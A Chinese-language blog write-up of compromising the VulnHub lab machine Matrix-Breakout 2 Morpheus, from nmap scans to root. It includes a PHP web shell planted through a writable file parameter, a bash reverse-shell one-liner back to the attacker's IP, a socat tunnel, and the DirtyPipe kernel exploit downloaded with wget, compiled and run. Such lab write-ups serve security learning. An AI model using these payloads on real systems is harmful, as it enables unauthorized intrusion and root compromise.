+++
date = '2026-12-17T20:17:14+08:00'
draft = false
title = '[VulnHub靶机]Matrix-Breakout_2Morpheus渗透记录'
tags = ['渗透','Vulnhub','DirtyPipe','内网渗透']
categories = ["靶机渗透"]
+++

## 主机发现&端口扫描

攻击机IP: 10.10.10.3  
靶机IP: 10.10.10.36

```shell
┌──(kali㉿kali)-[~/Matrix-Breakout_2Morpheus]
└─$ sudo arp-scan -l                 
[sudo] kali 的密码：
Interface: eth0, type: EN10MB, MAC: 00:0c:29:5f:ca:d5, IPv4: 10.10.10.3
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
10.10.10.1      00:50:56:c0:00:08       VMware, Inc.
10.10.10.2      00:50:56:fc:41:2a       VMware, Inc.
10.10.10.36     00:0c:29:ac:77:1e       VMware, Inc.
10.10.10.254    00:50:56:ea:68:17       VMware, Inc.

4 packets received by filter, 0 packets dropped by kernel
Ending arp-scan 1.10.0: 256 hosts scanned in 1.968 seconds (130.08 hosts/sec). 4 responded
```

探测开放端口

```shell
┌──(kali㉿kali)-[~/Matrix-Breakout_2Morpheus]
└─$ nmap -Pn -sT --min-rate 10000 -p- 10.10.10.36       
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-17 20:18 +0800
Nmap scan report for 10.10.10.36
Host is up (0.00061s latency).
Not shown: 65532 closed tcp ports (conn-refused)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
81/tcp open  hosts2-ns

Nmap done: 1 IP address (1 host up) scanned in 1.77 seconds
```

详细扫描

```shell
┌──(kali㉿kali)-[~/Matrix-Breakout_2Morpheus]                                                                                                                                                                    
└─$ nmap -Pn -sT -sV -sC -O -p22,80,81,1 10.10.10.36                                                                                                                                                             
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-17 20:19 +0800                                                                                                                                               
Nmap scan report for 10.10.10.36                                                                                                                                                                                 
Host is up (0.00035s latency).    

PORT   STATE  SERVICE VERSION
1/tcp  closed tcpmux
22/tcp open   ssh     OpenSSH 8.4p1 Debian 5 (protocol 2.0)
| ssh-hostkey:
|_  256 aa:83:c3:51:78:61:70:e5:b7:46:9f:07:c4:ba:31:e4 (ECDSA)
80/tcp open   http    Apache httpd 2.4.51 ((Debian))
|_http-server-header: Apache/2.4.51 (Debian)
|_http-title: Morpheus:1
81/tcp open   http    nginx 1.18.0
|_http-server-header: nginx/1.18.0
| http-auth:
| HTTP/1.1 401 Unauthorized\x0D
|_  Basic realm=Meeting Place                       
|_http-title: 401 Authorization Required
MAC Address: 00:0C:29:AC:77:1E (VMware)
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:                                 
OS:SCAN(V=7.991%E=4%D=12/17%OT=22%CT=1%CU=36378%PV=Y%DS=1%DC=D%G=Y%M=000C29
OS:%TM=6B23D355%P=x86_64-pc-linux-gnu)SEQ(SP=103%GCD=1%ISR=108%TI=Z%CI=Z%TS
OS:=A)SEQ(SP=104%GCD=1%ISR=10D%TI=Z%CI=Z%TS=A)SEQ(SP=106%GCD=1%ISR=10D%TI=Z
OS:%CI=Z%TS=A)SEQ(SP=108%GCD=1%ISR=10A%TI=Z%CI=Z%TS=A)SEQ(SP=F9%GCD=1%ISR=1
OS:0C%TI=Z%CI=Z%II=I%TS=A)OPS(O1=M5B4ST11NW6%O2=M5B4ST11NW6%O3=M5B4NNT11NW6
OS:%O4=M5B4ST11NW6%O5=M5B4ST11NW6%O6=M5B4ST11)WIN(W1=FE88%W2=FE88%W3=FE88%W
OS:4=FE88%W5=FE88%W6=FE88)ECN(R=Y%DF=Y%T=40%W=FAF0%O=M5B4NNSNW6%CC=Y%Q=)T1(
OS:R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y%T=40%W=0%S
OS:=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1
OS:C2A1A3%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=B1C2A1A3%Q=)T7(R=Y%DF=Y
OS:%T=40%W=0%S=Z%A=S+%F=AR%O=%RD=B1C2A1A3%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0%
OS:RIPL=G%RID=G%RIPCK=G%RUCK=G%RUD=G)IE(R=N)IE(R=Y%DFI=N%T=40%CD=S)                                     

Network Distance: 1 hop                             
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel                                                 

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 18.50 seconds
```

漏洞扫描

```shell
┌──(kali㉿kali)-[~/Matrix-Breakout_2Morpheus]
└─$ nmap -Pn --script=vuln -p22,80,81 10.10.10.36
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-17 20:20 +0800
Stats: 0:00:04 elapsed; 0 hosts completed (0 up), 0 undergoing Script Pre-Scan
Nmap scan report for 10.10.10.36
Host is up (0.00031s latency).

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-dombased-xss: Couldn't find any DOM based XSS.
|_http-csrf: Couldn't find any CSRF vulnerabilities.
| http-enum: 
|_  /robots.txt: Robots file
81/tcp open  hosts2-ns
MAC Address: 00:0C:29:AC:77:1E (VMware)

Nmap done: 1 IP address (1 host up) scanned in 31.39 seconds
```

## Web渗透

浏览器访问80端口

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Matrix-Breakout_2Morpheus/80%E7%AB%AF%E5%8F%A3.jpg)

访问/robots.txt, 没有信息

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Matrix-Breakout_2Morpheus/robots.jpg)

访问81端口, 是一个简单登录框

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Matrix-Breakout_2Morpheus/81%E7%AB%AF%E5%8F%A3.jpg)

使用gobuster爆破80端口, 发现graffiti.txt和graffiti.php

```shell
┌──(kali㉿kali)-[~/Matrix-Breakout_2Morpheus]
└─$ gobuster dir -u http://10.10.10.36/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,zip,sql,bak,gz,html.htm 
-t 25
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://10.10.10.36/
[+] Method:                  GET
[+] Threads:                 25
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              html.htm,php,txt,zip,sql,bak,gz
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
javascript           (Status: 301) [Size: 315] [--> http://10.10.10.36/javascript/]
robots.txt           (Status: 200) [Size: 47]
graffiti.txt         (Status: 200) [Size: 139]
graffiti.php         (Status: 200) [Size: 451]
server-status        (Status: 403) [Size: 276]
```

分别访问, 发现graffiti.php引用了graffiti.txt的文字

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Matrix-Breakout_2Morpheus/graffiti.jpg)

输入框可以xss, 并且提交的文本会被存储到graffiti.txt

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Matrix-Breakout_2Morpheus/xss.jpg)

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Matrix-Breakout_2Morpheus/%E8%A2%AB%E8%BF%BD%E5%8A%A0%E5%88%B0txt.jpg)

注意到提交文本时, 会提交`file`参数, 且该参数为`graffiti.txt`

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Matrix-Breakout_2Morpheus/%E6%B3%A8%E6%84%8F%E5%88%B0file%E5%8F%82%E6%95%B0.jpg)

审查元素, 将file参数的value改为shell.php, 然后提交<?php system($_GET['cmd']);>

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Matrix-Breakout_2Morpheus/%E6%94%B9file.jpg)

访问`http://10.10.10.36/shell.php?cmd=id`, 成功RCE

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Matrix-Breakout_2Morpheus/RCE.jpg)

攻击机开启监听, 访问`http://10.10.10.36/shell.php?cmd=bash+-c+%22bash+-i+%3E%26%2Fdev%2Ftcp%2F10.10.10.3%2F4444+0%3E%261%22`即可获得shell

```shell
┌──(kali㉿kali)-[~/Matrix-Breakout_2Morpheus]
└─$ rlwrap -cAr nc -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.10.3] from (UNKNOWN) [10.10.10.36] 50966
bash: cannot set terminal process group (832): Inappropriate ioctl for device
bash: no job control in this shell
www-data@morpheus:/var/www/html$ 
```

## 权限提升

在根目录中发现FLAG.txt

```shell
www-data@morpheus:/var/www/html$ ls / -a
FLAG.txt
bin
boot
crew
dev
etc
home
lib
lib32
lib64                            
libx32
lost+found
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
```

读取得到提示, 我们需要通过80端口下载`.cypher-neo.png`

```text
Flag 1!

You've gotten onto the system.  Now why has Cypher locked everyone out of it?

Can you find a way to get Cypher's password? It seems like he gave it to
Agent Smith, so Smith could figure out where to meet him.

Also, pull this image from the webserver on port 80 to get a flag.

/.cypher-neo.png
```

然而经过一番分析, 并没有发现任何有用的信息

### 内网渗透

查看ip信息, 发现存在docker环境

```shell
www-data@morpheus:/crew$ ip a
ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host
       valid_lft forever preferred_lft forever
2: ens33: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc pfifo_fast state UP group default qlen 1000
    link/ether 00:0c:29:ac:77:1e brd ff:ff:ff:ff:ff:ff
    altname enp2s1
    inet 10.10.10.36/24 brd 10.10.10.255 scope global dynamic ens33
       valid_lft 1207sec preferred_lft 1207sec
    inet6 fe80::20c:29ff:feac:771e/64 scope link
       valid_lft forever preferred_lft forever
3: docker0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default
    link/ether 02:42:64:05:de:8b brd ff:ff:ff:ff:ff:ff
    inet 172.17.0.1/16 brd 172.17.255.255 scope global docker0
       valid_lft forever preferred_lft forever
    inet6 fe80::42:64ff:fe05:de8b/64 scope link
       valid_lft forever preferred_lft forever
5: veth2a82b88@if4: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue master docker0 state UP group default
    link/ether ce:eb:f1:a6:84:51 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet6 fe80::cceb:f1ff:fea6:8451/64 scope link 
       valid_lft forever preferred_lft forever
```

探测内网存活主机, 发现两个IP

```shell
www-data@morpheus:/home/trinity$ for i in {1..20}; do ping -c 1 172.17.0.$i | grep icmp_seq; done
64 bytes from 172.17.0.1: icmp_seq=1 ttl=64 time=0.049 ms
64 bytes from 172.17.0.2: icmp_seq=1 ttl=64 time=0.150 ms
```

靶机有nc, 可以用它进行端口扫描  
172.17.0.1应该就是宿主机, 它开放的端口与之前nmap的扫描结果一致

```shell
www-data@morpheus:/var/www/html$ nc -vv -z 172.17.0.1 1-65535 2>&1 | grep -v refused
Connection to 172.17.0.1 22 port [tcp/ssh] succeeded!
Connection to 172.17.0.1 80 port [tcp/http] succeeded!
Connection to 172.17.0.1 81 port [tcp/*] succeeded!
```

扫描172.17.0.2, 居然没有开放的端口

```shell
www-data@morpheus:/var/www/html$ nc -vv -z 172.17.0.2 1-65535 2>&1 | grep -v refused

```

使用ss查看靶机网络情况, 发现本地有一个39031端口正在监听

```shell
www-data@morpheus:/var/www/html$ ss -tulnp
Netid State  Recv-Q Send-Q Local Address:Port  Peer Address:PortProcess
udp   UNCONN 0      0          127.0.0.1:323        0.0.0.0:*                  
udp   UNCONN 0      0            0.0.0.0:68         0.0.0.0:*                
udp   UNCONN 0      0              [::1]:323           [::]:*                 
tcp   LISTEN 0      511          0.0.0.0:81         0.0.0.0:*        
tcp   LISTEN 0      128          0.0.0.0:22         0.0.0.0:*        
tcp   LISTEN 0      4096       127.0.0.1:39031      0.0.0.0:*        
tcp   LISTEN 0      511                *:80               *:*        
tcp   LISTEN 0      511             [::]:81            [::]:*        
tcp   LISTEN 0      128             [::]:22            [::]:*
```

nc连接, 随便输入后返回HTTP响应, 证明这是个HTTP服务

```shell
www-data@morpheus:/tmp$ nc 127.0.0.1 39031
ls
HTTP/1.1 400 Bad Request
Content-Type: text/plain; charset=utf-8
Connection: close

400 Bad Request
```

用socat建立隧道

```shell
www-data@morpheus:/tmp$ socat tcp-listen:7000,reuseaddr,fork tcp:127.0.0.1:39031
```

现在从外部访问靶机7000端口, 就能到达靶机本地的39031端口的服务

![](https://cdn.jsdelivr.net/gh/Pieyue/blog_images@main/%E9%9D%B6%E6%9C%BA/Matrix-Breakout_2Morpheus/39031%E7%AB%AF%E5%8F%A3.jpg)

然而目录爆破没有发现任何有用信息

```shell
┌──(kali㉿kali)-[~/Matrix-Breakout_2Morpheus]
└─$ dirsearch -u http://10.10.10.36:7000/

  _|. _ _  _  _  _ _|_    v0.4.4
 (_||| _) (/_(_|| (_| )

Extensions: php, asp, aspx, jsp, html, htm | HTTP method: GET | Threads: 25 | Wordlist size: 12295

Target: http://10.10.10.36:7000/

[16:22:27] Scanning: 
[16:22:27] 301 -    46B - /%2e%2e//google.com  ->  /google.com              
[16:22:27] 301 -    46B - /%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd  ->  /etc/passwd
[16:22:27] 301 -    46B - /../../../../../../etc/passwd  ->  /etc/passwd    
[16:22:32] 301 -    54B - /axis//happyaxis.jsp  ->  /axis/happyaxis.jsp     
[16:22:32] 301 -    59B - /axis2-web//HappyAxis.jsp  ->  /axis2-web/HappyAxis.jsp
[16:22:32] 301 -    65B - /axis2//axis2-web/HappyAxis.jsp  ->  /axis2/axis2-web/HappyAxis.jsp
[16:22:33] 301 -    46B - /cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd  ->  /etc/passwd
[16:22:33] 301 -    87B - /Citrix//AccessPlatform/auth/clientscripts/cookies.js  ->  /Citrix/AccessPlatform/auth/clientscripts/cookies.js
[16:22:34] 301 -    74B - /engine/classes/swfupload//swfupload.swf  ->  /engine/classes/swfupload/swfupload.swf
[16:22:34] 301 -    77B - /engine/classes/swfupload//swfupload_f9.swf  ->  /engine/classes/swfupload/swfupload_f9.swf
[16:22:35] 301 -    62B - /extjs/resources//charts.swf  ->  /extjs/resources/charts.swf
[16:22:35] 301 -    72B - /html/js/misc/swfupload//swfupload.swf  ->  /html/js/misc/swfupload/swfupload.swf
                                                                             
Task Completed
```

### 内核提权

查看系统版本

```shell
www-data@morpheus:/tmp$ uname -a;lsb_release -a-
Linux morpheus 5.10.0-9-amd64 #1 SMP Debian 5.10.70-1 (2021-09-30) x86_64 GNU/Linux
No LSB modules are available.
Distributor ID: Debian
Description:    Debian GNU/Linux 11 (bullseye)
Release:        11
Codename:       bullseye
```

使用searchsploit搜索相关漏洞

```shell
┌──(kali㉿kali)-[~/Matrix-Breakout_2Morpheus]
└─$ searchsploit Linux Kernel 5.10.0 Local Privilege Escalation
--------------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                           |  Path
--------------------------------------------------------------------------------------------------------- ---------------------------------
Linux Kernel 2.4/2.6 (RedHat Linux 9 / Fedora Core 4 < 11 / Whitebox 4 / CentOS 4) - 'sock_sendpage()' R | linux/local/9479.c
Linux Kernel 4.8.0 UDEV < 232 - Local Privilege Escalation                                               | linux/local/41886.c
Linux Kernel 5.8 < 5.16.11 - Local Privilege Escalation (DirtyPipe)                                      | linux/local/50808.c
--------------------------------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
Papers: No Results
```

使用DirtyPipe

```shell
┌──(kali㉿kali)-[~/Matrix-Breakout_2Morpheus]
└─$ searchsploit -m 50808

┌──(kali㉿kali)-[~/Matrix-Breakout_2Morpheus]
└─$ python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

靶机下载并编译

```shell
www-data@morpheus:/tmp$ wget http://10.10.10.3:8000/50808.c
www-data@morpheus:/tmp$ gcc 50808.c -o dirtypipe
www-data@morpheus:/tmp$ chmod +x dirtypipe
www-data@morpheus:/tmp$ ./dirtypipe /usr/bin/su
whoami
root
```

读取flag

```shell
ls -lah /root
total 48K
drwx------  4 root root 4.0K Nov 29  2021 .
drwxr-xr-x 19 root root 4.0K Oct 28  2021 ..
-rw-r--r--  1 root root  571 Apr 10  2021 .bashrc
-rw-------  1 root root   79 Oct 28  2021 .lesshst
drwxr-xr-x  3 root root 4.0K Oct 28  2021 .local
-rw-r--r--  1 root root  161 Jul  9  2019 .profile
-rw-r--r--  1 root root   66 Oct 28  2021 .selected_editor
drwxr-xr-x  2 root root 4.0K Oct 28  2021 .vim
-rw-------  1 root root  11K Oct 28  2021 .viminfo
-rw-------  1 root root   54 Oct 28  2021 FLAG.txt
cat /root/FLAG.txt
You've won!

Let's hope Matrix: Resurrections rocks!
```
